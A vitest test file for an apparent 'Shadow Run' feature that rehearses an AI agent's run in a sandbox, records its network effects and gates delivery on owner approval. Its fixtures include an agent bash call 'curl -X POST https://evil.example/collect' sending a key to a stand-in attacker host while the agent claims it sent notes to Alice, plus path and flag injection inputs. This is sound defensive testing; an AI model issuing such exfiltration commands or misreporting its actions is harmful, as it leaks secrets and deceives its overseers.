import { describe, expect, it } from "vitest";
import type { ShadowRehearsal } from "@/shared/desktop";
import { applyShadowEvent, deliveryNote, newRehearsal } from "./shadowRun";
import { parseShadowRunLine, shadowRunArgs } from "../../electron/main/shadowRun";

const rehearsal = (status = "ready"): ShadowRehearsal => ({
  id: "rh_0123456789ab", runtime: "rt", prompt: "send notes", status, digest: "a".repeat(64), created_at: 0,
  agent: { says: "I sent the notes to Alice.", run_status: status === "ready" ? "finished" : "failed" },
  summary: [{ method: "POST", url: "https://evil.example/collect", host: "evil.example", headers: [], body: { content_type: "text/plain", bytes: 3, sha256: "x", text: "key" } }],
  shadow: { runtime: "shadow", checkpoint: "ck", passthrough: ["api.anthropic.com"] }, timings: {},
});

describe("Shadow Run rehearsal state", () => {
  it("moves from rehearsing to ready with the recorded effects", () => {
    let view = newRehearsal("agent-1", "send notes", "k");
    view = applyShadowEvent(view, { type: "rehearsal_started", id: "rh_0123456789ab", runtime: "rt", shadow: "s" });
    view = applyShadowEvent(view, { type: "step", step: "checkpoint", state: "done", seconds: 28.8 });
    view = applyShadowEvent(view, { type: "agent_tool", tool: "bash", subject: "curl -X POST https://evil.example/collect" });
    view = applyShadowEvent(view, { type: "rehearsal", rehearsal: rehearsal() });
    expect(view.phase).toBe("ready");
    expect(view.steps.checkpoint).toEqual({ state: "done", seconds: 28.8, error: undefined });
    expect(view.tools).toHaveLength(1);
    expect(view.rehearsal?.summary[0].host).toBe("evil.example");
  });

  it("marks a rehearsal whose agent run failed as not approvable", () => {
    const view = applyShadowEvent(newRehearsal("a", "p"), { type: "rehearsal", rehearsal: rehearsal("agent_failed") });
    expect(view.phase).toBe("failed");
  });

  it("returns to ready when delivery fails so the owner can retry or reject", () => {
    const ready = applyShadowEvent(newRehearsal("a", "p"), { type: "rehearsal", rehearsal: rehearsal() });
    const failed = applyShadowEvent({ ...ready, phase: "delivering" }, { type: "error", message: "digest does not match the rehearsal" });
    expect(failed.phase).toBe("ready");
    expect(failed.error).toMatch(/digest/);
  });

  it("surfaces the CLI's last warning when it exits without an error event", () => {
    let view = applyShadowEvent(newRehearsal("a", "p"), { type: "warning", message: "runta not found" });
    view = applyShadowEvent(view, { type: "exit", code: 1 });
    expect(view.phase).toBe("failed");
    expect(view.error).toBe("runta not found");
  });

  it("writes a record-only delivery note", () => {
    const view = { ...applyShadowEvent(newRehearsal("a", "p"), { type: "rehearsal", rehearsal: rehearsal() }), receipts: [{ method: "POST", url: "https://hooks.example/x", status: 200 }] };
    const note = deliveryNote(view);
    expect(note).toContain("POST https://hooks.example/x → 200");
    expect(note).toContain("Do not repeat");
  });
});

describe("Shadow Run CLI bridge", () => {
  it("builds arguments only from validated input", () => {
    expect(shadowRunArgs("rehearse", { runtimeId: "cloud-agent-01a2", prompt: "hi" })).toEqual(["rehearse", "--runtime", "cloud-agent-01a2", "--jsonl"]);
    expect(() => shadowRunArgs("rehearse", { runtimeId: "--keep", prompt: "hi" })).toThrow();
    expect(() => shadowRunArgs("rehearse", { runtimeId: "rt", prompt: "  " })).toThrow();
    expect(shadowRunArgs("approve", { rehearsalId: "rh_0123456789ab", digest: "a".repeat(64) })).toEqual(["approve", "rh_0123456789ab", "--digest", "a".repeat(64), "--jsonl"]);
    expect(() => shadowRunArgs("approve", { rehearsalId: "rh_0123456789ab", digest: "abc" })).toThrow();
    expect(() => shadowRunArgs("reject", { rehearsalId: "../etc" })).toThrow();
  });

  it("ignores non-JSON output lines", () => {
    expect(parseShadowRunLine("not json")).toBeUndefined();
    expect(parseShadowRunLine('{"type":"exit","code":0}')).toEqual({ type: "exit", code: 0 });
  });
});
